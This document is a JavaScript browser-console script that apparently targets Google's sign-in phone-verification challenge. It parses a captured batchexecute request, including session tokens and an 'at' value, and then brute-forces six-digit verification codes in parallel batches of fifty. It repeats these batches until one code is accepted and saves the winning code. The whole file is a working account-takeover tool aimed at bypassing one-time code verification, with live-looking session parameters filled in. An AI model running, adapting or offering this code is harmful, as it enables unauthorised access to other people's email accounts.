(async (url, rawFormData) => {
  const N = 50;

  // digit range
  const MIN = 100000;
  const MAX = 999999;

  const REQID_INCREMENT = 100000;

  function parseGoogleRequest(requestUrl, formDataRaw) {
    const urlObj = new URL(requestUrl.trim());
    const urlParams = urlObj.searchParams;

    const formParams = new URLSearchParams(
      formDataRaw.trim().replace(/&$/, "")
    );
    const at = formParams.get("at");
    const fReqRaw = formParams.get("f.req");

    if (!at || !fReqRaw) {
      throw new Error("form data must include f.req and at");
    }

    const outer = JSON.parse(fReqRaw);
    const rpcid = outer[0][0][0];
    const inner = JSON.parse(outer[0][0][1]);
    const meta = Object.fromEntries(inner[6][0]);

    const ctx = {
      urlBase: urlObj.origin + urlObj.pathname,
      rpcids: urlParams.get("rpcids") || rpcid,
      sourcePath: urlParams.get("source-path"),
      fSid: urlParams.get("f.sid"),
      bl: urlParams.get("bl"),
      hl: urlParams.get("hl") || "en-US",
      authuser: urlParams.get("authuser") || meta.authuser,
      tl: urlParams.get("TL") || meta.TL,
      dsh: urlParams.get("dsh") || meta.dsh,
      reqId: parseInt(urlParams.get("_reqid"), 10),
      rt: urlParams.get("rt") || "c",
      at,
      meta,
      outerTemplate: outer,
      innerTemplate: inner,
    };

    console.log("Extracted from URL + form data:", {
      fSid: ctx.fSid,
      bl: ctx.bl,
      tl: ctx.tl,
      dsh: ctx.dsh,
      reqId: ctx.reqId,
      at: ctx.at,
      cid: ctx.meta.cid,
      ifkv: ctx.meta.ifkv,
      sampleCode: ctx.innerTemplate[3][8][1],
    });

    return ctx;
  }

  const ctx = parseGoogleRequest(url, rawFormData);
  let currentReqId = ctx.reqId;

  const used = new Set();

  function randomInRange(min, max) {
    return Math.floor(Math.random() * (max - min + 1)) + min;
  }

  function generateUniqueDigits() {
    while (true) {
      const num = randomInRange(MIN, MAX).toString();

      if (!used.has(num)) {
        used.add(num);
        return num;
      }
    }
  }

  function getNextReqId() {
    const id = currentReqId;
    currentReqId += REQID_INCREMENT;
    return id;
  }

  function buildUrl(reqId) {
    const params = new URLSearchParams({
      rpcids: ctx.rpcids,
      "source-path": ctx.sourcePath,
      "f.sid": ctx.fSid,
      bl: ctx.bl,
      hl: ctx.hl,
      authuser: ctx.authuser,
      TL: ctx.tl,
      _reqid: String(reqId),
      rt: ctx.rt,
    });

    if (ctx.dsh) {
      params.set("dsh", ctx.dsh);
    }

    return `${ctx.urlBase}?${params.toString()}`;
  }

  function buildBody(code) {
    const inner = JSON.parse(JSON.stringify(ctx.innerTemplate));
    inner[3][8][1] = code;

    const outer = JSON.parse(JSON.stringify(ctx.outerTemplate));
    outer[0][0][1] = JSON.stringify(inner);

    return (
      "f.req=" +
      encodeURIComponent(JSON.stringify(outer)) +
      "&at=" +
      encodeURIComponent(ctx.at)
    );
  }

  async function sendRequest(code) {
    const reqId = getNextReqId();
    const requestUrl = buildUrl(reqId);

    try {
      const res = await fetch(requestUrl, {
        method: "POST",
        credentials: "include",
        headers: {
          "content-type":
            "application/x-www-form-urlencoded;charset=UTF-8",
        },
        body: buildBody(code),
      });

      const text = await res.text();

      const invalid = text.includes("INVALID_INPUT");

      console.log(
        `[REQID ${reqId}]`,
        code,
        invalid ? "INVALID" : "SUCCESS"
      );

      return {
        code,
        reqId,
        invalid,
        text,
      };
    } catch (err) {
      console.error(`[REQID ${reqId}]`, code, err);

      return {
        code,
        reqId,
        invalid: true,
        error: err,
      };
    }
  }

  while (true) {
    const batch = [];

    for (let i = 0; i < N; i++) {
      const code = generateUniqueDigits();
      batch.push(sendRequest(code));
    }

    const results = await Promise.all(batch);

    const success = results.find((r) => !r.invalid);

    if (success) {
      console.log("=================================");
      console.log("FOUND SUCCESS:", success.code);
      console.log("REQID:", success.reqId);
      console.log("=================================");

      window.successDigits = success.code;
      window.successReqId = success.reqId;
      window.successResponse = success.text;

      break;
    }

    console.log("No success in this batch, retrying...");
  }
})(
  "https://accounts.google.com/v3/signin/_/AccountsSignInUi/data/batchexecute?rpcids=B4hajb&source-path=%2Fv3%2Fsignin%2Fchallenge%2Fipp%2Fverify&f.sid=2490314433601007998&bl=boq_identityfrontendauthuiserver_20260526.05_p1&hl=en-US&authuser=0&TL=APouJz63MBF6P_zoMLuz-iX-gE2ZXTW-MltDyLkZStUYuOJSkcyVc5akU1TkwIvU&dsh=S-1323716525%3A1780173903975258&_reqid=860309&rt=c",
  "f.req=%5B%5B%5B%22B4hajb%22%2C%22%5B1%2C3%2Cnull%2C%5B9%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%5Bnull%2C%5C%2256234%5C%22%2Cnull%2C2%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2C2%2C3%2C1%5D%5D%2C%5Bnull%2C%5C%22mail%5C%22%2Cnull%2Cnull%2C%5C%22https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F%5C%22%5D%2Cnull%2C%5B%5B%5B%5C%22TL%5C%22%2C%5C%22APouJz63MBF6P_zoMLuz-iX-gE2ZXTW-MltDyLkZStUYuOJSkcyVc5akU1TkwIvU%5C%22%5D%2C%5B%5C%22authuser%5C%22%2C%5C%220%5C%22%5D%2C%5B%5C%22cid%5C%22%2C%5C%223%5C%22%5D%2C%5B%5C%22continue%5C%22%2C%5C%22https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F%5C%22%5D%2C%5B%5C%22dsh%5C%22%2C%5C%22S-1323716525%3A1780173903975258%5C%22%5D%2C%5B%5C%22emr%5C%22%2C%5C%221%5C%22%5D%2C%5B%5C%22flowEntry%5C%22%2C%5C%22AccountChooser%5C%22%5D%2C%5B%5C%22flowName%5C%22%2C%5C%22GlifWebSignIn%5C%22%5D%2C%5B%5C%22followup%5C%22%2C%5C%22https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F%5C%22%5D%2C%5B%5C%22ifkv%5C%22%2C%5C%22AWa2PauOzyXsIIL5Ojd5WuiCKyirPqz2-xcZ3r9ebMlt9dj0BFtb5IkubnCpFGVbLyKQmMHMC-SFLw%5C%22%5D%2C%5B%5C%22osid%5C%22%2C%5C%221%5C%22%5D%2C%5B%5C%22pstMsg%5C%22%2C%5C%220%5C%22%5D%2C%5B%5C%22service%5C%22%2C%5C%22mail%5C%22%5D%5D%2C%5C%22accounts.google.com%5C%22%2C%5C%22%2Fv3%2Fsignin%2Fchallenge%2Fipp%2Fverify%5C%22%5D%2Cnull%2C%5B%5D%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at=ABqZGiwM7E-bHA1a3ffRgwcDvgtH%3A1780173904323&"
);
